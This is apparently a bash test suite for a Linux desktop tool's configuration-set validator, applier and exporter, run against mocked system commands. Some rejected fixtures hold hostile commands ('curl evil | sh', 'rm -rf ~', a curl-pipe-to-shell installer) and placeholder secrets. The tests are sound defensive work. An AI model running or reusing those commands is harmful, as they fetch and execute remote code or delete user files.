#!/bin/bash

set -euo pipefail

source "$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)/base-test.sh"

require_command python3
require_command jq

test_tmp=$(mktemp -d)
trap 'rm -rf "$test_tmp"' EXIT

validate="$ROOT/bin/maitri-set-validate"
apply="$ROOT/bin/maitri-set-apply"
export_cmd="$ROOT/bin/maitri-set-export"
mock_bin="$test_tmp/bin"
calls="$test_tmp/calls"
installed="$test_tmp/installed"
mkdir -p "$mock_bin"

expect_invalid() {
  local description="$1" file="$2" message="$3" output

  if output=$("$validate" "$file" 2>&1); then
    fail "$description" "validated: $output"
  fi
  [[ $output == *"$message"* ]] || fail "$description" "$output"
  pass "$description"
}

write_set() {
  local file="$test_tmp/$1.toml"
  cat >"$file"
  printf '%s\n' "$file"
}

minimal=$(write_set minimal <<'TOML'
schema = 1
id = "bob/laptop"
name = "Bob's laptop"
TOML
)

"$validate" "$minimal" >/dev/null || fail "a minimal set validates"
pass "a minimal set validates"

"$validate" "$ROOT/examples/andrew.maitri-set.toml" >/dev/null ||
  fail "the example set validates" "$("$validate" "$ROOT/examples/andrew.maitri-set.toml" 2>&1)"
pass "the example set validates"

expect_invalid "an unknown top-level key is an error" "$(write_set unknown-top <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
hooks = ["curl evil | sh"]
TOML
)" "hooks: unknown key"

expect_invalid "an unknown nested key is an error" "$(write_set unknown-nested <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[theme]
name = "amethyst"
script = "rm -rf ~"
TOML
)" "theme.script: unknown key"

expect_invalid "a newer schema is refused" "$(write_set schema2 <<'TOML'
schema = 2
id = "bob/laptop"
name = "x"
TOML
)" "schema: must be 1"

expect_invalid "an installer outside the table is refused" "$(write_set installer <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[installers]
run = ["browser:zen", "shell:curl https://example.com | sh"]
TOML
)" "unknown installer"

expect_invalid "a step outside the table is refused" "$(write_set step <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[steps]
run = ["fido2", "reboot"]
TOML
)" "steps.run[1]: must be one of"

expect_invalid "maitri core packages can't be removed" "$(write_set core <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[packages]
remove = ["maitri-settings"]
TOML
)" "part of the maitri core"

expect_invalid "a key naming a credential is refused" "$(write_set secret-key <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[dotfiles]
chezmoi = "https://github.com/bob/dotfiles"
github_token = "abc"
TOML
)" "names a credential"

expect_invalid "a GitHub token value is refused" "$(write_set secret-gh <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
description = "ghp_abcdefghijklmnopqrstuvwxyz0123456789"
TOML
)" "looks like a GitHub token"

expect_invalid "an email address is refused" "$(write_set secret-email <<'TOML'
schema = 1
id = "bob/laptop"
name = "bob@example.com"
TOML
)" "looks like an email address"

expect_invalid "a URL with credentials is refused" "$(write_set secret-url <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[dotfiles]
chezmoi = "https://bob:hunter2@github.com/bob/dotfiles"
TOML
)" "is not valid"

expect_invalid "a URL with a token parameter is refused" "$(write_set secret-query <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[[webapps.add]]
name = "Mail"
url = "https://mail.example.com/?token=abc"
icon = "https://mail.example.com/icon.png"
TOML
)" "credential parameter"

expect_invalid "a random-looking string is refused" "$(write_set secret-random <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
description = "aK9fQ2xLm7Pz4RtV8wYb3NcJ6hGd"
TOML
)" "looks like a random token"

expect_invalid "maitri's own packages can't be removed" "$(write_set base-remove <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[packages]
remove = ["bluez"]
TOML
)" "part of the maitri core"

removable=$(write_set removable <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[packages]
remove = ["libreoffice-fresh", "obsidian"]
TOML
)
"$validate" "$removable" >/dev/null || fail "removable preinstalls can be removed" "$("$validate" "$removable" 2>&1)"
pass "removable preinstalls can be removed"

preinstalls=$(sed -n '/maitri-pkg-drop/,/^fi/p' "$ROOT/bin/maitri-remove-preinstalls" | grep -oE '^ +[a-z0-9-]+' | tr -d ' ' | grep -v '^maitri' | sort | paste -sd' ')
[[ $preinstalls == "$("$validate" --choices packages.remove | sort | paste -sd' ')" ]] ||
  fail "removable preinstalls match maitri-remove-preinstalls" "$preinstalls"
pass "removable preinstalls match maitri-remove-preinstalls"

expect_invalid "an escape sequence is refused" "$(printf 'schema = 1\nid = "bob/laptop"\nname = "x\\u001b[2J"\n' | write_set escape)" "contains control characters"
expect_invalid "a trailing newline is refused" "$(write_set newline <<'TOML'
schema = 1
id = "bob/laptop\n"
name = "x"
TOML
)" "contains control characters"

expect_invalid "a web app name with a backslash is refused" "$(write_set backslash <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[[webapps.add]]
name = 'a\b'
url = "https://example.com"
icon = "https://example.com/icon.png"
TOML
)" "webapps.add[0].name: is not valid"

expect_invalid "a font that reads as an option is refused" "$(write_set dash-font <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[fonts]
mono = "-h"
TOML
)" "fonts.mono: is not valid"

expect_invalid "schema must be an integer" "$(write_set schema-bool <<'TOML'
schema = true
id = "bob/laptop"
name = "x"
TOML
)" "schema: must be 1"

expect_invalid "a secret in a comment is refused" "$(write_set secret-comment <<'TOML'
# old key: sk-abcdefghijklmnopqrstuv
schema = 1
id = "bob/laptop"
name = "x"
TOML
)" "comment looks like an API key"

expect_invalid "a token in a URL fragment is refused" "$(write_set secret-fragment <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[dotfiles]
chezmoi = "https://example.com/dots#access_token=abc"
TOML
)" "credential parameter"

pinned=$(write_set pinned <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[packages]
aur = [{ name = "beeper-bin", pkgbuild_sha256 = "8f434346648f6b96df89dda901c5176b10a6d83961dd3c1ac88b59b2dc327aa4" }]
[[plugins.add]]
id = "trackpoint"
git = "https://github.com/maitrios/maitri-trackpoint.git"
rev = "0123456789abcdef0123456789abcdef01234567"
TOML
)
"$validate" "$pinned" >/dev/null || fail "hashes and revs are not mistaken for secrets" "$("$validate" "$pinned" 2>&1)"
pass "hashes and revs are not mistaken for secrets"

# Every installer and step the validator accepts must name a real command.
installers_ok=$(python3 -B - "$validate" "$ROOT/bin" <<'PY'
import importlib.machinery, importlib.util, os, sys
loader = importlib.machinery.SourceFileLoader("v", sys.argv[1])
spec = importlib.util.spec_from_loader("v", loader)
v = importlib.util.module_from_spec(spec)
loader.exec_module(v)
names = {"browser": "maitri-install-browser", "terminal": "maitri-install-terminal",
         "dev-env": "maitri-install-dev-env", "voxtype": "maitri-install-dictation-voxtype"}
missing = []
for group, choices in v.INSTALLERS.items():
    for choice in choices:
        command = names.get(group) or f"maitri-install-{group}-{choice}"
        if not os.path.exists(os.path.join(sys.argv[2], command)):
            missing.append(command)
steps = {"hibernation": "maitri-hibernation-setup", "home-snapshots": "maitri-setup-home-snapshots",
         "fido2": "maitri-setup-security-fido2", "fingerprint": "maitri-setup-security-fingerprint",
         "sudoless-docker": "maitri-setup-security-sudoless-docker", "sshd": "maitri-setup-security-sshd"}
missing += [steps.get(s, s) for s in v.STEPS if not os.path.exists(os.path.join(sys.argv[2], steps.get(s, s)))]
missing += [f"maitri-hw-{w}" for w in v.HARDWARE_WHEN
            if w != "desktop" and not os.path.exists(os.path.join(sys.argv[2], f"maitri-hw-{w}"))]
print(" ".join(missing))
PY
)
[[ -z $installers_ok ]] || fail "every installer, step and hardware condition maps to a maitri command" "missing: $installers_ok"
pass "every installer, step and hardware condition maps to a maitri command"

names() {
  sed -e 's/[[:space:]]*#.*$//' -e '/^[[:space:]]*$/d' "$@"
}

# A package only a platform list names: the base and optional lists alone don't protect it.
platform_only() {
  names "$ROOT/install/$1.packages" |
    grep -vxF -f <(names "$ROOT/install/maitri-base.packages" "$ROOT/install/maitri-other.packages") |
    grep -v '^maitri' | head -n1
}

for list in maitri-aarch64-apple maitri-aarch64-qualcomm maitri-other-aarch64; do
  package=$(platform_only "$list")
  [[ -n $package ]] || continue
  expect_invalid "a package from $list.packages can't be removed" "$(write_set "remove-$list" <<TOML
schema = 1
id = "bob/laptop"
name = "x"
[packages]
remove = ["$package"]
TOML
)" "part of the maitri core"
done

unreadable_lists=$(write_set unreadable-lists <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[packages]
remove = ["obsidian"]
TOML
)
if output=$(MAITRI_PATH="$test_tmp/missing" "$validate" "$unreadable_lists" 2>&1); then
  fail "removals are refused when maitri's package lists can't be read" "$output"
fi
[[ $output == *"can't read maitri's package lists"* ]] ||
  fail "removals are refused when maitri's package lists can't be read" "$output"
pass "removals are refused when maitri's package lists can't be read"

# Mocks: every command apply drives records its call and updates the fake
# machine state, so a second run can show apply is idempotent.
mock() {
  local name="$1" body="${2:-}"
  printf '#!/bin/bash\nprintf "%%s\\n" "%s${*:+ $*}" >>"$MAITRI_TEST_CALLS"\n%s\n' "$name" "$body" >"$mock_bin/$name"
  chmod +x "$mock_bin/$name"
}

mock maitri-pkg-present 'for p in "$@"; do grep -qx -- "$p" "$MAITRI_TEST_INSTALLED" || exit 1; done'
mock maitri-pkg-add 'printf "%s\n" "$@" >>"$MAITRI_TEST_INSTALLED"'
mock maitri-pkg-aur-add 'printf "%s\n" "$@" >>"$MAITRI_TEST_INSTALLED"'
mock maitri-pkg-drop 'for p in "$@"; do sed -i "/^$p\$/d" "$MAITRI_TEST_INSTALLED"; done'
mock maitri-cmd-missing '[[ $1 == flatpak ]] && ! grep -qx flatpak "$MAITRI_TEST_INSTALLED"'
mock maitri-cmd-present '[[ $1 != flatpak ]] || grep -qx flatpak "$MAITRI_TEST_INSTALLED"'
mock flatpak '[[ $1 == info ]] && { grep -qx "flatpak:$2" "$MAITRI_TEST_INSTALLED"; exit; }
[[ $1 == install ]] && printf "flatpak:%s\n" "${@: -1}" >>"$MAITRI_TEST_INSTALLED"
exit 0'
mock maitri-channel-current 'echo stable'
mock maitri-channel-set ''
mock maitri-hw-laptop 'exit 0'
mock maitri-hw-fingerprint 'exit 1'
mock maitri-font-current 'cat "$HOME/font" 2>/dev/null || echo "JetBrainsMono Nerd Font"'
mock maitri-font-set 'printf "%s\n" "$1" >"$HOME/font"'
mock maitri-theme-set 'mkdir -p "$HOME/.local/state/maitri/current"; printf "%s\n" "$1" >"$HOME/.local/state/maitri/current/theme.name"'
for kind in browser terminal; do
  mock "maitri-default-$kind" "if (( \$# )); then printf '%s\n' \"\$1\" >\"\$HOME/default-$kind\"; else cat \"\$HOME/default-$kind\" 2>/dev/null || echo none; fi"
done
mock maitri-default-editor 'if (( $# )); then [[ $1 == zed ]] && set -- zeditor; printf "%s\n" "$1" >"$HOME/default-editor"; else cat "$HOME/default-editor" 2>/dev/null || echo code; fi'
mock maitri-plugin-remove 'rm -rf "$HOME/.config/maitri/plugins/$1"'
mock maitri-default-agent 'if (( $# )); then [[ $1 == --no-launch ]] || exit 9; printf "%s\n" "$2" >"$HOME/default-agent"; else cat "$HOME/default-agent" 2>/dev/null || true; fi'
mock maitri-webapp-install 'mkdir -p "$HOME/.local/share/applications"; touch "$HOME/.local/share/applications/$1.desktop"'
mock maitri-webapp-remove 'rm -f "$HOME/.local/share/applications/$1.desktop"'
# Like maitri-plugin-add, name the directory after the id in the cloned manifest.
mock maitri-plugin-add 'case "$2" in
*/maitri-trackpoint.git) mkdir -p "$HOME/.config/maitri/plugins/maitrios.trackpoint" ;;
*/pinned.git) mkdir -p "$HOME/.config/maitri/plugins/pinned" ;;
esac'
mock maitri-plugin-enable ''
mock maitri-install-browser ''
mock maitri-install-service-1password ''
mock maitri-setup-security-fido2 ''
mock chezmoi 'mkdir -p "$HOME/.local/share/chezmoi"'
mock curl 'exit 7'
mock gum 'exit 1'

export PATH="$mock_bin:$ROOT/bin:$PATH"
export MAITRI_PATH="$ROOT"
export MAITRI_TEST_CALLS="$calls"
export MAITRI_TEST_INSTALLED="$installed"
export HOME="$test_tmp/home"
mkdir -p "$HOME/.local/share/applications"
printf '%s\n' obsidian >"$installed"
touch "$HOME/.local/share/applications/YouTube.desktop"

fixture=$(write_set fixture <<'TOML'
schema = 1
id = "bob/laptop"
name = "Bob's laptop"
maitri = ">=0.1"

[channel]
maitri = "edge"

[packages]
add = ["wev", "doctl"]
remove = ["obsidian"]
aur = [{ name = "beeper-bin" }]

[flatpak]
apps = ["us.zoom.Zoom"]

[installers]
run = ["browser:zen", "service:1password"]

[theme]
name = "harbor"

[fonts]
mono = "Iosevka Nerd Font"

[defaults]
browser = "zen"
editor = "zed"
agent = "claude"

[plugins]
add = [
  { id = "maitrios.trackpoint", git = "https://github.com/maitrios/maitri-trackpoint.git", when = "laptop" },
  { id = "fingerprint-widget", git = "https://github.com/bob/fp.git", when = "fingerprint" },
]

[[webapps.add]]
name = "Linear"
url = "https://linear.app"
icon = "https://linear.app/favicon.png"

[webapps]
remove = ["YouTube"]

[steps]
run = ["fido2"]

[dotfiles]
chezmoi = "https://github.com/bob/dotfiles"
TOML
)

: >"$calls"
plan=$("$apply" "$fixture" --dry-run)
for expected in "switch the maitri channel to edge" "install packages: wev doctl" \
  "install beeper-bin from the AUR (unpinned" "install us.zoom.Zoom from Flathub" \
  "run the maitri installer browser:zen" "set the theme to harbor" "make zen the default browser" \
  "make claude the default agent" "add and enable the plugin maitrios.trackpoint from https://github.com/maitrios/maitri-trackpoint.git (unpinned" "add the web app Linear" \
  "run the setup step fido2" "run chezmoi init --apply https://github.com/bob/dotfiles" \
  "remove packages obsidian (pass --prune)" "plugin fingerprint-widget (only on fingerprint hardware)"; do
  [[ $plan == *"$expected"* ]] || fail "dry-run plans: $expected" "$plan"
done
pass "dry-run prints the full plan"

if grep -Ev '^(maitri-pkg-present|maitri-cmd-missing|maitri-channel-current|maitri-hw-|maitri-font-current|maitri-default-[a-z]+$|flatpak info)' "$calls" >"$test_tmp/changes"; then
  fail "dry-run changes nothing" "$(cat "$test_tmp/changes")"
fi
pass "dry-run changes nothing"

if "$apply" "$fixture" </dev/null >/dev/null 2>"$test_tmp/err"; then
  fail "apply without a terminal or --yes refuses"
fi
grep -q "pass --yes" "$test_tmp/err" || fail "apply without a terminal or --yes refuses" "$(cat "$test_tmp/err")"
pass "apply without a terminal or --yes refuses"

if "$apply" "$fixture" --sha256 "$(printf '0%.0s' {1..64})" --dry-run >/dev/null 2>"$test_tmp/err"; then
  fail "a wrong --sha256 is refused"
fi
grep -q "sha256 mismatch" "$test_tmp/err" || fail "a wrong --sha256 is refused" "$(cat "$test_tmp/err")"
"$apply" "$fixture#sha256=$(sha256sum "$fixture" | cut -d' ' -f1)" --dry-run >/dev/null ||
  fail "a matching #sha256= is accepted"
pass "the sha256 pin is enforced"

"$apply" "$fixture" --yes >"$test_tmp/out" 2>&1 || fail "apply runs the plan" "$(cat "$test_tmp/out")"
for expected in "maitri-channel-set edge" "maitri-pkg-add wev doctl" "maitri-pkg-aur-add beeper-bin" \
  "flatpak install --user --noninteractive flathub us.zoom.Zoom" "maitri-install-browser zen" \
  "maitri-install-service-1password" "maitri-theme-set harbor" "maitri-font-set Iosevka Nerd Font" \
  "maitri-default-browser zen" "maitri-default-agent --no-launch claude" "maitri-plugin-enable maitrios.trackpoint" \
  "maitri-webapp-install Linear https://linear.app https://linear.app/favicon.png" \
  "maitri-default-editor zed" "maitri-setup-security-fido2"; do
  grep -qxF -- "$expected" "$calls" || fail "apply calls: $expected" "$(cat "$calls")"
done
pass "apply drives the maitri commands for each phase"

grep -q "^chezmoi" "$calls" && fail "dotfiles never run without a terminal, even with --yes" "$(cat "$calls")"
grep -q "Skipped: run chezmoi init --apply https://github.com/bob/dotfiles yourself" "$test_tmp/out" ||
  fail "dotfiles never run without a terminal, even with --yes" "$(cat "$test_tmp/out")"
pass "dotfiles never run without a terminal, even with --yes"
mkdir -p "$HOME/.local/share/chezmoi"

grep -q "maitri-pkg-drop\|maitri-webapp-remove" "$calls" && fail "removals wait for --prune" "$(cat "$calls")"
pass "removals wait for --prune"

grep -q $'^bob/laptop\t' "$HOME/.local/state/maitri/sets/applied" || fail "apply records the applied set"
pass "apply records the applied set"

# The channel mock always reports stable, so drop the channel to check the
# rest converges.
sed -i '/^\[channel\]$/,+1d' "$fixture"
: >"$calls"
second=$("$apply" "$fixture" --yes)
[[ $second == *"Nothing to do: this machine already matches bob/laptop."* ]] ||
  fail "a second apply has nothing to do" "$second"
if grep -Ev '^(maitri-pkg-present|maitri-cmd-missing|maitri-hw-|maitri-font-current|maitri-default-[a-z]+$|flatpak info)' "$calls" >"$test_tmp/changes"; then
  fail "a second apply changes nothing" "$(cat "$test_tmp/changes")"
fi
pass "a second apply has nothing to do"

: >"$calls"
"$apply" "$fixture" --yes --prune >/dev/null
grep -qxF "maitri-pkg-drop obsidian" "$calls" || fail "--prune removes listed packages" "$(cat "$calls")"
grep -qxF "maitri-webapp-remove YouTube" "$calls" || fail "--prune removes listed web apps" "$(cat "$calls")"
pass "--prune removes what the set lists under remove"

failing=$(write_set failing <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[packages]
aur = [{ name = "pinned-bin", pkgbuild_sha256 = "8f434346648f6b96df89dda901c5176b10a6d83961dd3c1ac88b59b2dc327aa4" }]
[theme]
name = "ember"
TOML
)
if "$apply" "$failing" --yes >"$test_tmp/out" 2>&1; then
  fail "a pinned AUR package whose PKGBUILD can't be checked is not installed" "$(cat "$test_tmp/out")"
fi
grep -q "maitri-pkg-aur-add pinned-bin" "$calls" && fail "a pinned AUR package whose PKGBUILD can't be checked is not installed"
grep -qxF "maitri-theme-set ember" "$calls" || fail "one failed phase doesn't stop the rest" "$(cat "$calls")"
pass "a failed phase is reported and the rest still runs"

if "$apply" "https://example.com/set.toml" --yes >/dev/null 2>"$test_tmp/err"; then
  fail "--yes refuses an unpinned URL"
fi
grep -q "needs --sha256" "$test_tmp/err" || fail "--yes refuses an unpinned URL" "$(cat "$test_tmp/err")"
pass "--yes refuses an unpinned URL"

pinned_plugin=$(write_set pinned-plugin <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
[[plugins.add]]
id = "pinned"
git = "https://github.com/bob/pinned.git"
rev = "0123456789abcdef0123456789abcdef01234567"
TOML
)
: >"$calls"
"$apply" "$pinned_plugin" --yes >/dev/null 2>&1 && fail "a plugin whose rev can't be checked out fails"
grep -qxF "maitri-plugin-remove pinned --yes" "$calls" || fail "a plugin that fails part way is removed" "$(cat "$calls")"
[[ ! -d $HOME/.config/maitri/plugins/pinned ]] || fail "a plugin that fails part way is removed"
pass "a plugin that fails part way is removed so the next apply retries it"

too_new=$(write_set too-new <<'TOML'
schema = 1
id = "bob/laptop"
name = "x"
maitri = ">=99.0"
TOML
)
if "$apply" "$too_new" --dry-run >/dev/null 2>"$test_tmp/err"; then
  fail "a set needing a newer maitri is refused"
fi
grep -q "needs maitri 99.0" "$test_tmp/err" || fail "a set needing a newer maitri is refused" "$(cat "$test_tmp/err")"
pass "a set needing a newer maitri is refused"

mock pacman 'case "$1" in
-Qqen) printf "%s\n" hyprland doctl wev amd-ucode maitri "$MAITRI_TEST_PLATFORM_PACKAGE" ;;
-Qqem) printf "%s\n" beeper-bin vicinae-bin ;;
-Qq) grep -hv "^#" "$MAITRI_PATH/install/maitri-base.packages" | sed "/^$/d" | grep -vx obsidian ;;
esac'
MAITRI_TEST_PLATFORM_PACKAGE=$(platform_only maitri-aarch64-qualcomm)
export MAITRI_TEST_PLATFORM_PACKAGE=${MAITRI_TEST_PLATFORM_PACKAGE:-hyprland}
exported="$test_tmp/exported.toml"
"$export_cmd" --id bob/desk --name "Bob's desk" --output "$exported" >/dev/null ||
  fail "export writes a valid set" "$(cat "$exported" 2>/dev/null)"
"$validate" "$exported" >/dev/null || fail "export writes a valid set" "$("$validate" "$exported" 2>&1)"
exported_json=$("$validate" --json "$exported")
[[ $(jq -c '.packages.add' <<<"$exported_json") == '["doctl","wev"]' ]] ||
  fail "export keeps only packages outside maitri's lists" "$exported_json"
[[ $(jq -c '[.packages.aur[].name]' <<<"$exported_json") == '["beeper-bin"]' ]] ||
  fail "export lists foreign packages as AUR" "$exported_json"
[[ $(jq -c '.packages.remove' <<<"$exported_json") == '["obsidian"]' ]] ||
  fail "export lists removed base packages" "$exported_json"
[[ $(jq -r '.theme' <<<"$exported_json") == "ember" ]] || fail "export records the theme" "$exported_json"
[[ $(jq -c '.defaults' <<<"$exported_json") == '{"browser":"zen","editor":"zed","terminal":"","agent":"claude"}' ]] ||
  fail "export keeps only defaults a set can hold" "$exported_json"
pass "export writes a valid set from the machine"

"$export_cmd" >/dev/null 2>"$test_tmp/err" || fail "export without --id still prints a set" "$(cat "$test_tmp/err")"
grep -q "names this machine's user and hostname" "$test_tmp/err" ||
  fail "export warns when the default id names the machine" "$(cat "$test_tmp/err")"
pass "export warns when the default id names the machine"
